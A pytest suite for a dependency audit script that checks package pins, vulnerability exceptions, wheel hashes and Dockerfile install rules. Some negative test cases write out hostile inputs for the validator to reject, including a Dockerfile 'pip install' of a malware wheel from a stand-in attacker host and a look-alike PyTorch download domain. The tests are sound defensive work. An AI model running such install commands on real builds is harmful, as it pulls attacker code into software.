from __future__ import annotations

from copy import deepcopy

import pytest

from scripts.production_dependency_audit import (
  AuditPolicyError,
  _clean_pip_environment,
  validate_audit_report,
  validate_dockerfile_policy,
  validate_exception_usage_boundaries,
  validate_requirements_policy,
  validate_resolution_report,
  read_requirements_tree,
)


REQUIREMENTS = """\
--extra-index-url https://download.pytorch.org/whl/cpu
fastapi==0.135.4
torch==2.13.0+cpu
torchvision==0.28.0+cpu
PyJWT[crypto]==2.13.0
"""

SPACY_MODEL_WHEEL = (
  "https://github.com/explosion/spacy-models/releases/download/"
  "en_core_web_sm-3.8.0/en_core_web_sm-3.8.0-py3-none-any.whl"
  "#sha256=1932429db727d4bff3deed6b34cfc05df17794f4a52eeb26cf8928f7c1a0fb85"
)

DOCKERFILE = """\
FROM wolfi AS dependencies-cpu
RUN apk add --no-cache python-3.14=3.14.11_git20261230-r0 py3.14-pip=26.3.1-r0
COPY requirements.txt .
RUN python3.14 -m pip install --target /opt/python --requirement requirements.txt
FROM base AS production
COPY --from=dependencies-cpu /runtime /runtime
FROM dependencies-cpu AS development
RUN python3.14 -m pip install --target /opt/python pytest
"""


def audit_report() -> dict:
  return {
    "dependencies": [
      {"name": "fastapi", "version": "0.135.4", "vulns": []},
      {
        "name": "torch",
        "skip_reason": (
          "Dependency not found on PyPI and could not be audited: torch (2.13.0+cpu)"
        ),
      },
      {
        "name": "torchvision",
        "skip_reason": (
          "Dependency not found on PyPI and could not be audited: torchvision (0.28.0+cpu)"
        ),
      },
      {"name": "PyJWT", "version": "2.13.0", "vulns": []},
      {"name": "starlette", "version": "1.6.0", "vulns": []},
      {"name": "llama-index-core", "version": "0.14.23", "vulns": []},
    ],
    "fixes": [],
  }


def resolution_report() -> dict:
  return {
    "install": [
      {
        "download_info": {
          "url": (
            "https://download-r2.pytorch.org/whl/cpu/"
            "torch-2.13.0%2Bcpu-cp312-cp312-manylinux_2_28_x86_64.whl"
          ),
          "archive_info": {"hash": f"sha256={'a' * 64}"},
        },
        "metadata": {"name": "torch", "version": "2.13.0+cpu"},
      },
      {
        "download_info": {
          "url": (
            "https://download-r2.pytorch.org/whl/cpu/"
            "torchvision-0.28.0%2Bcpu-cp312-cp312-manylinux_2_28_x86_64.whl"
          ),
          "archive_info": {"hashes": {"sha256": "b" * 64}},
        },
        "metadata": {"name": "torchvision", "version": "0.28.0+cpu"},
      },
      {
        "download_info": {
          "url": "https://files.pythonhosted.org/packages/fastapi.whl",
          "archive_info": {"hash": f"sha256={'c' * 64}"},
        },
        "metadata": {"name": "fastapi", "version": "0.135.4"},
      },
    ]
  }


def test_accepts_only_the_exact_public_pytorch_cpu_audit_blind_spots():
  direct_requirements = validate_requirements_policy(REQUIREMENTS)

  skipped, exceptions = validate_audit_report(audit_report(), direct_requirements)

  assert skipped == {"torch": "2.13.0+cpu", "torchvision": "0.28.0+cpu"}
  assert exceptions == {}


def test_accepts_only_the_exact_hash_pinned_spacy_model_wheel():
  requirements = validate_requirements_policy(f"{REQUIREMENTS}{SPACY_MODEL_WHEEL}\n")

  assert requirements["en-core-web-sm"] == ("en_core_web_sm", "3.8.0")
  with pytest.raises(AuditPolicyError, match="pinned"):
    validate_requirements_policy(
      f"{REQUIREMENTS}{SPACY_MODEL_WHEEL.replace('1932429d', '2932429d')}\n"
    )

  report = audit_report()
  report["dependencies"].append({
    "name": "en-core-web-sm",
    "skip_reason": (
      "Dependency not found on PyPI and could not be audited: en-core-web-sm (3.8.0)"
    ),
  })
  skipped, exceptions = validate_audit_report(report, requirements)
  assert skipped["en-core-web-sm"] == "3.8.0"
  assert exceptions == {}


def test_accepts_only_the_owner_approved_unfixed_transitive_nltk_advisory():
  requirements = validate_requirements_policy(
    f"{REQUIREMENTS}llama-index-core==0.14.23\n"
  )
  report = audit_report()
  report["dependencies"].append({
    "name": "nltk",
    "version": "3.10.3",
    "vulns": [{
      "id": "PYSEC-2026-3740",
      "fix_versions": [],
      "aliases": ["CVE-2026-81726", "GHSA-8mgp-746c-j5xp"],
      "description": "Path sandbox bypass in selected model persistence APIs.",
    }],
  })

  skipped, exceptions = validate_audit_report(report, requirements)

  assert skipped == {"torch": "2.13.0+cpu", "torchvision": "0.28.0+cpu"}
  assert exceptions == {"nltk": "3.10.3/PYSEC-2026-3740"}


def test_accepts_only_the_owner_approved_unfixed_transitive_accelerate_advisory():
  requirements = validate_requirements_policy(
    f"{REQUIREMENTS}unstructured-inference==1.6.13\n"
  )
  report = audit_report()
  report["dependencies"].extend([
    {"name": "unstructured-inference", "version": "1.6.13", "vulns": []},
    {
      "name": "accelerate",
      "version": "1.14.0",
      "vulns": [{
        "id": "CVE-2026-69112",
        "fix_versions": [],
        "aliases": ["GHSA-4j2p-28q2-5m79"],
        "description": "Path traversal through untrusted sharded checkpoint indexes.",
      }],
    },
  ])

  skipped, exceptions = validate_audit_report(report, requirements)

  assert skipped == {"torch": "2.13.0+cpu", "torchvision": "0.28.0+cpu"}
  assert exceptions == {"accelerate": "1.14.0/CVE-2026-69112"}


@pytest.mark.parametrize(
  ("mutation", "message"),
  [
    (lambda dependency: dependency.update(version="1.14.1"), "accelerate==1.14.0"),
    (
      lambda dependency: dependency["vulns"][0].update(fix_versions=["1.14.1"]),
      "expired",
    ),
    (
      lambda dependency: dependency["vulns"].append({
        "id": "CVE-new",
        "fix_versions": [],
        "aliases": [],
        "description": "another issue",
      }),
      "vulnerabilities",
    ),
  ],
)
def test_rejects_any_accelerate_exception_drift(mutation, message):
  requirements = validate_requirements_policy(
    f"{REQUIREMENTS}unstructured-inference==1.6.13\n"
  )
  report = audit_report()
  report["dependencies"].append({
    "name": "unstructured-inference",
    "version": "1.6.13",
    "vulns": [],
  })
  dependency = {
    "name": "accelerate",
    "version": "1.14.0",
    "vulns": [{
      "id": "CVE-2026-69112",
      "fix_versions": [],
      "aliases": ["GHSA-4j2p-28q2-5m79"],
      "description": "Path traversal through untrusted sharded checkpoint indexes.",
    }],
  }
  mutation(dependency)
  report["dependencies"].append(dependency)

  with pytest.raises(AuditPolicyError, match=message):
    validate_audit_report(report, requirements)


def test_rejects_accelerate_exception_without_the_exact_transitive_owner():
  report = audit_report()
  report["dependencies"].append({
    "name": "accelerate",
    "version": "1.14.0",
    "vulns": [{
      "id": "CVE-2026-69112",
      "fix_versions": [],
      "aliases": ["GHSA-4j2p-28q2-5m79"],
      "description": "Path traversal through untrusted sharded checkpoint indexes.",
    }],
  })

  with pytest.raises(AuditPolicyError, match="unstructured-inference"):
    validate_audit_report(report, validate_requirements_policy(REQUIREMENTS))


def test_rejects_malformed_accelerate_exception_with_package_specific_evidence():
  requirements = validate_requirements_policy(
    f"{REQUIREMENTS}unstructured-inference==1.6.13\n"
  )
  report = audit_report()
  report["dependencies"].extend([
    {"name": "unstructured-inference", "version": "1.6.13", "vulns": []},
    {"name": "accelerate", "version": "1.14.0", "vulns": [None]},
  ])

  with pytest.raises(AuditPolicyError, match="accelerate exception evidence"):
    validate_audit_report(report, requirements)


@pytest.mark.parametrize(
  ("mutation", "message"),
  [
    (lambda dependency: dependency.update(version="3.10.4"), "nltk==3.10.3"),
    (
      lambda dependency: dependency["vulns"][0].update(fix_versions=["3.10.4"]),
      "expired",
    ),
    (
      lambda dependency: dependency["vulns"].append({
        "id": "PYSEC-new",
        "fix_versions": [],
        "aliases": [],
        "description": "another issue",
      }),
      "vulnerabilities",
    ),
    (lambda dependency: dependency["vulns"][0].pop("fix_versions"), "malformed"),
  ],
)
def test_rejects_any_nltk_exception_drift(mutation, message):
  requirements = validate_requirements_policy(
    f"{REQUIREMENTS}llama-index-core==0.14.23\n"
  )
  report = audit_report()
  dependency = {
    "name": "nltk",
    "version": "3.10.3",
    "vulns": [{
      "id": "PYSEC-2026-3740",
      "fix_versions": [],
      "aliases": ["CVE-2026-81726"],
      "description": "Path sandbox bypass.",
    }],
  }
  mutation(dependency)
  report["dependencies"].append(dependency)

  with pytest.raises(AuditPolicyError, match=message):
    validate_audit_report(report, requirements)


def test_rejects_nltk_exception_without_the_exact_transitive_owner():
  requirements = validate_requirements_policy(REQUIREMENTS)
  report = audit_report()
  report["dependencies"].append({
    "name": "nltk",
    "version": "3.10.3",
    "vulns": [{
      "id": "PYSEC-2026-3740",
      "fix_versions": [],
      "aliases": [],
      "description": "Path sandbox bypass.",
    }],
  })

  with pytest.raises(AuditPolicyError, match="llama-index-core"):
    validate_audit_report(report, requirements)


def test_forbids_project_owned_nltk_imports(tmp_path):
  safe = tmp_path / "safe.py"
  safe.write_text("from pathlib import Path\n", encoding="utf-8")
  validate_exception_usage_boundaries([tmp_path])

  unsafe = tmp_path / "unsafe.py"
  unsafe.write_text(
    "from nltk.parse.transitionparser import TransitionParser\n",
    encoding="utf-8",
  )
  with pytest.raises(AuditPolicyError, match="direct NLTK usage"):
    validate_exception_usage_boundaries([tmp_path])


@pytest.mark.parametrize(
  "source",
  [
    "import accelerate\n",
    "from accelerate import load_checkpoint_in_model\n",
    '__import__("accelerate")\n',
    "loader.load_checkpoint_and_dispatch(model, checkpoint)\n",
  ],
)
def test_forbids_project_owned_accelerate_and_vulnerable_checkpoint_apis(
  tmp_path,
  source,
):
  unsafe = tmp_path / "unsafe.py"
  unsafe.write_text(source, encoding="utf-8")

  with pytest.raises(AuditPolicyError, match="Accelerate checkpoint usage"):
    validate_exception_usage_boundaries([tmp_path])


@pytest.mark.parametrize(
  ("expected", "replacement"),
  [
    (
      "--extra-index-url https://download.pytorch.org/whl/cpu",
      "--extra-index-url https://mirror.example.invalid/pytorch",
    ),
    (
      "--extra-index-url https://download.pytorch.org/whl/cpu",
      "--extra-index-url https://user:secret@download.pytorch.org/whl/cpu",
    ),
    ("torch==2.13.0+cpu", "torch==2.13.1+cpu"),
    ("torch==2.13.0+cpu", "torch==2.13.0"),
  ],
)
def test_rejects_drifted_pytorch_pin_or_source(expected, replacement):
  candidate = REQUIREMENTS.replace(expected, replacement)

  with pytest.raises(AuditPolicyError):
    validate_requirements_policy(candidate)


@pytest.mark.parametrize(
  ("name", "reason"),
  [
    ("torch", "Dependency not found on PyPI and could not be audited: torch (2.13.1+cpu)"),
    ("numpy", "Dependency not found on PyPI and could not be audited: numpy (2.4.6)"),
  ],
)
def test_rejects_every_drifted_or_new_unaudited_dependency(name, reason):
  report = audit_report()
  if name == "torch":
    next(item for item in report["dependencies"] if item["name"] == name)["skip_reason"] = reason
  else:
    report["dependencies"].append({"name": name, "skip_reason": reason})

  with pytest.raises(AuditPolicyError, match="unaudited"):
    validate_audit_report(report, validate_requirements_policy(REQUIREMENTS))


def test_rejects_vulnerabilities_missing_direct_dependencies_and_version_drift():
  direct_requirements = validate_requirements_policy(REQUIREMENTS)
  vulnerable = audit_report()
  vulnerable["dependencies"][-1]["vulns"] = [{"id": "PYSEC-test"}]
  with pytest.raises(AuditPolicyError, match="vulnerabilities"):
    validate_audit_report(vulnerable, direct_requirements)

  missing = audit_report()
  missing["dependencies"] = [
    item for item in missing["dependencies"] if item["name"] != "fastapi"
  ]
  with pytest.raises(AuditPolicyError, match="did not report"):
    validate_audit_report(missing, direct_requirements)

  drifted = deepcopy(audit_report())
  next(item for item in drifted["dependencies"] if item["name"] == "PyJWT")["version"] = "2.13.1"
  with pytest.raises(AuditPolicyError, match="resolved PyJWT"):
    validate_audit_report(drifted, direct_requirements)

  contradictory_skip = audit_report()
  next(
    item for item in contradictory_skip["dependencies"] if item["name"] == "torch"
  )["vulns"] = [{"id": "PYSEC-test"}]
  with pytest.raises(AuditPolicyError, match="malformed"):
    validate_audit_report(contradictory_skip, direct_requirements)


def test_requires_exact_hashed_official_wheel_resolution_for_both_blind_spots():
  resolved = validate_resolution_report(resolution_report())

  assert resolved == {"torch": "2.13.0+cpu", "torchvision": "0.28.0+cpu"}


@pytest.mark.parametrize(
  ("package", "field", "value"),
  [
    ("torch", "url", "https://download.pytorch.org.evil.example/whl/cpu/torch.whl"),
    ("torch", "url", "https://download.pytorch.org/whl/cu130/torch.whl"),
    ("torch", "url", "https://user:secret@download.pytorch.org/whl/cpu/torch.whl"),
    ("torch", "url", "https://download.pytorch.org:invalid/whl/cpu/torch.whl"),
    ("torchvision", "version", "0.28.1+cpu"),
    ("torchvision", "hash", "sha256=missing"),
  ],
)
def test_rejects_drifted_or_unverifiable_wheel_resolution(package, field, value):
  report = resolution_report()
  item = next(entry for entry in report["install"] if entry["metadata"]["name"] == package)
  if field == "version":
    item["metadata"]["version"] = value
  elif field == "hash":
    item["download_info"]["archive_info"] = {"hash": value}
  else:
    item["download_info"][field] = value

  with pytest.raises(AuditPolicyError, match="wheel"):
    validate_resolution_report(report)


def test_keeps_the_docker_build_on_the_single_checked_requirements_source():
  validate_dockerfile_policy(DOCKERFILE)

  with pytest.raises(AuditPolicyError, match="patched build toolchain"):
    validate_dockerfile_policy(
      DOCKERFILE.replace(
        " py3.14-pip=26.3.1-r0",
        "",
      )
    )

  with pytest.raises(AuditPolicyError, match="Dockerfile"):
    validate_dockerfile_policy(
      "RUN pip install --extra-index-url https://download.pytorch.org/whl/cpu "
      "-r requirements.txt\n"
    )

  with pytest.raises(AuditPolicyError, match="Dockerfile"):
    validate_dockerfile_policy(
      "ENV PIP_EXTRA_INDEX_URL=https://mirror.example.invalid/pytorch\n"
      "RUN pip install --user -r requirements.txt\n"
    )

  with pytest.raises(AuditPolicyError, match="Dockerfile"):
    validate_dockerfile_policy(
      "RUN pip install --find-links https://mirror.example.invalid/wheels "
      "--user -r requirements.txt\n"
    )

  with pytest.raises(AuditPolicyError, match="Dockerfile"):
    validate_dockerfile_policy("COPY requirements.txt .\n")

  with pytest.raises(AuditPolicyError, match="Dockerfile"):
    validate_dockerfile_policy(
      DOCKERFILE.replace(
        "FROM base AS production\n",
        "FROM base AS production\nRUN pip install --user malware@https://evil.invalid/malware.whl\n",
      )
    )


def test_flattens_only_local_peer_requirement_files(tmp_path):
  (tmp_path / "base.txt").write_text(REQUIREMENTS, encoding="utf-8")
  aggregate = tmp_path / "requirements.txt"
  aggregate.write_text("-r base.txt\n", encoding="utf-8")

  assert "torch==2.13.0+cpu" in read_requirements_tree(aggregate)

  aggregate.write_text("-r ../outside.txt\n", encoding="utf-8")
  with pytest.raises(AuditPolicyError, match="local peer"):
    read_requirements_tree(aggregate)


def test_removes_inherited_pip_source_and_tls_overrides(monkeypatch):
  monkeypatch.setenv("PIP_INDEX_URL", "https://user:secret@example.invalid/simple")
  monkeypatch.setenv("PIP_FIND_LINKS", "https://mirror.example.invalid/wheels")
  monkeypatch.setenv("PIP_TRUSTED_HOST", "download.pytorch.org")
  monkeypatch.setenv("AUDIT_SAFE_SENTINEL", "preserved")

  environment = _clean_pip_environment()

  assert environment["AUDIT_SAFE_SENTINEL"] == "preserved"
  assert environment["PIP_CONFIG_FILE"] == "/dev/null"
  assert environment["PIP_DISABLE_PIP_VERSION_CHECK"] == "1"
  assert environment["PIP_NO_INPUT"] == "1"
  assert set(key for key in environment if key.startswith("PIP_")) == {
    "PIP_CONFIG_FILE",
    "PIP_DISABLE_PIP_VERSION_CHECK",
    "PIP_NO_INPUT",
  }
